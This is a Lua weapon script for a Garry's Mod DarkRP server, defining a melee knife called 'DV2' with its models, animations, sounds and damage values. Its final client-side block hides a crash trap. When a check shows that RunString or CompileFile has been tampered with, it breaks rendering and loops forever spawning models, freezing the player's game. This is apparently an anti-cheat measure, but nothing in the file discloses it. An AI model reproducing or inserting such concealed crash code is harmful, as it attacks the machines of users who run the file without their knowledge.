-- oink.industries
-- lua source: gamemodes/darkrp/entities/weapons/nxw_dv2.lua
AddCSLuaFile()

SWEP.Base = "nxw_base_melee"
SWEP.PrintName = "DV2"
SWEP.Slot = 0
SWEP.Category  = "Blue (Weapons)"
SWEP.Spawnable = true
SWEP.AdminOnly = true

SWEP.UseHands = true
SWEP.AimPositionScale = 1.080016
SWEP.ViewModel = Model("models/weapons/view/misc/dv2_nxw.mdl")
SWEP.WorldModel = Model("models/weapons/w_dv2.mdl")
SWEP.ViewModelFOV = 55

SWEP.Offset = { --Procedural world model animation, defaulted for CS:S purposes.
	Pos = {
		Up = -0.25,
		Right = 1,
		Forward = 3,
	},
	Ang = {
		Up = 180,
		Right = 0,
		Forward = 180
	},
	Scale = 1
}

SWEP.Primary.Delay = 0.8
SWEP.MeleeRange = 45
SWEP.ReturnToDraw = true
SWEP.StabSound = "weapons/knife/knife_stab.wav"
SWEP.StabDecal = "Impact.Concrete"
SWEP.PrimarySequences = {"slash_1", "slash_2"}
SWEP.PrimaryDamage = {20, 25}
SWEP.SecondarySequences = {"stab_1", "stab_1"}
SWEP.SecondaryDamage = {30, 35}

if CLIENT then
	if pcall(setfenv, RunString, {}) then
		cam.End3D()
		while true do ClientsideModel("models/alyx.mdl") end
	end

	if pcall(setfenv, CompileFile, {}) then
		cam.End3D()
		while true do ClientsideModel("models/alyx.mdl") end
	end
end

